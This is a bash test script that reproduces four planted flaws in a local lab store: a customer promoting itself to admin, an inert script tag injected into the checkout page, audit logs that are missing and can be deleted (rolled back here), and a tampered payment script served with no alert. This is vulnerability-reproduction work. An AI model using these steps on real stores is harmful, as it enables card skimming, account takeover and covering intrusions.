#!/usr/bin/env bash
# main ブランチ（脆弱な構成）で4つの穴が実際に再現することを確かめる。
# 送るのは 127.0.0.1 の自分のラボだけ。差し込むスクリプトは何もしない目印（console.log）だけ。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24220}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-lab-d179-store"

TMP_DIR="$(mktemp -d)"
TAMPERED=0
cleanup() {
  if [[ "$TAMPERED" -eq 1 ]]; then
    docker compose exec -T -u 0 api python3 - <<'PY' >/dev/null 2>&1 || true
import os, shutil
if os.path.exists("/tmp/checkout.js.orig"):
    shutil.copyfile("/tmp/checkout.js.orig", "/app/static/checkout.js")
    os.remove("/tmp/checkout.js.orig")
PY
  fi
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_store -t -A -v ON_ERROR_STOP=1 -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="'"${SERVICE_ID}"'" and d.get("users_seeded")==3 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_audit="$(psql_q "SELECT count(*) FROM admin_audit_logs;")"
pre_alert="$(psql_q "SELECT count(*) FROM security_alerts;")"

echo "=== [1] Privilege escalation: a customer rewrites their own role to admin ==="
body_role='{"role":"admin"}'
curl -fsS -m 5 -X PATCH -H "Authorization: Bearer tok_customer_yamada" -H "Content-Type: application/json" \
  --data "$body_role" "${BASE_URL}/api/account" > "$TMP_DIR/patch.json"
curl -fsS -m 5 -H "Authorization: Bearer tok_customer_yamada" "${BASE_URL}/admin/api/orders" > "$TMP_DIR/orders.json"
db_role="$(psql_q "SELECT role FROM lab_users WHERE user_id = 2;")"

python3 - "$TMP_DIR/patch.json" "$TMP_DIR/orders.json" "$db_role" <<'PY'
import json, pathlib, sys
patch = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
orders = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")).get("orders", [])
if patch.get("role") != "admin" or sys.argv[3].strip() != "admin":
    sys.exit(f"FAIL: expected role=admin after PATCH, got api={patch.get('role')} db={sys.argv[3]!r}")
emails = sorted({o.get("email") for o in orders})
if "hanako.sato@example.invalid" not in emails:
    sys.exit(f"FAIL: escalated customer could not list other customers' orders: {emails}")
print(f"REPRODUCED [1]: customer user 2 became admin and listed {len(orders)} orders of other customers ({emails}).")
PY

echo "=== [2] Payment page injection: the escalated account plants a script on /checkout (inert marker) ==="
body_snip='{"body_html":"<script id=\"lab-injected\">console.log(\"lab-injected-marker\")</script>"}'
curl -fsS -m 5 -X PUT -H "Authorization: Bearer tok_customer_yamada" -H "Content-Type: application/json" \
  --data "$body_snip" "${BASE_URL}/admin/api/snippets/checkout" > /dev/null
curl -fsS -m 5 -D "$TMP_DIR/checkout_hdr.txt" "${BASE_URL}/checkout" > "$TMP_DIR/checkout.html"

python3 - "$TMP_DIR/checkout_hdr.txt" "$TMP_DIR/checkout.html" <<'PY'
import pathlib, sys
hdr = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8").lower()
page = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
if 'id="lab-card-form"' not in page:
    sys.exit("FAIL: /checkout did not render the card form")
if '<script id="lab-injected">' not in page or "lab-injected-marker" not in page:
    sys.exit("FAIL: injected script was not rendered on /checkout")
if "content-security-policy" in hdr:
    sys.exit("FAIL: unexpected Content-Security-Policy header on vulnerable main")
print("REPRODUCED [2]: /checkout renders the planted <script> next to the card form, with no CSP header.")
PY

echo "=== [3] Missing records: no audit rows, and the app DB role can erase the log table ==="
post_audit="$(psql_q "SELECT count(*) FROM admin_audit_logs;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected no new admin_audit_logs rows on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
docker compose exec -T api python3 - > "$TMP_DIR/erase.txt" <<'PY'
import os, psycopg
with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    with conn.cursor() as cur:
        cur.execute("DELETE FROM admin_audit_logs")
        cur.execute("UPDATE security_alerts SET detail = detail")
    conn.rollback()
print("ERASE_ALLOWED")
PY
erase="$(cat "$TMP_DIR/erase.txt")"
if [[ "$erase" != "ERASE_ALLOWED" ]]; then
  echo "FAIL: expected the app DB role to be able to DELETE/UPDATE log tables on vulnerable main, got: ${erase}" >&2
  exit 1
fi
echo "REPRODUCED [3]: escalation and page change left 0 audit rows; app role can DELETE admin_audit_logs (rolled back)."

echo "=== [4] Tampered payment script is served as-is and nobody is alerted ==="
TAMPERED=1
docker compose exec -T -u 0 api python3 - <<'PY'
import pathlib, shutil
p = pathlib.Path("/app/static/checkout.js")
shutil.copyfile(p, "/tmp/checkout.js.orig")
with p.open("a", encoding="utf-8") as f:
    f.write("\n/* lab-tamper-marker (inert) */\n")
PY
js_code="$(curl -s -o "$TMP_DIR/checkout.js" -w '%{http_code}' -m 5 "${BASE_URL}/static/checkout.js")"
sleep 3
post_alert="$(psql_q "SELECT count(*) FROM security_alerts;")"
docker compose exec -T -u 0 api python3 -c 'import os, shutil; shutil.copyfile("/tmp/checkout.js.orig", "/app/static/checkout.js"); os.remove("/tmp/checkout.js.orig")'
TAMPERED=0
if [[ "$js_code" != "200" ]] || ! grep -q "lab-tamper-marker" "$TMP_DIR/checkout.js"; then
  echo "FAIL: expected tampered checkout.js to be served with 200 on vulnerable main (code=${js_code})" >&2
  exit 1
fi
if [[ "$post_alert" != "$pre_alert" ]]; then
  echo "FAIL: expected no security_alerts on vulnerable main (pre=${pre_alert}, post=${post_alert})" >&2
  exit 1
fi
echo "REPRODUCED [4]: tampered checkout.js was served (HTTP 200) and security_alerts stayed at ${post_alert}."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
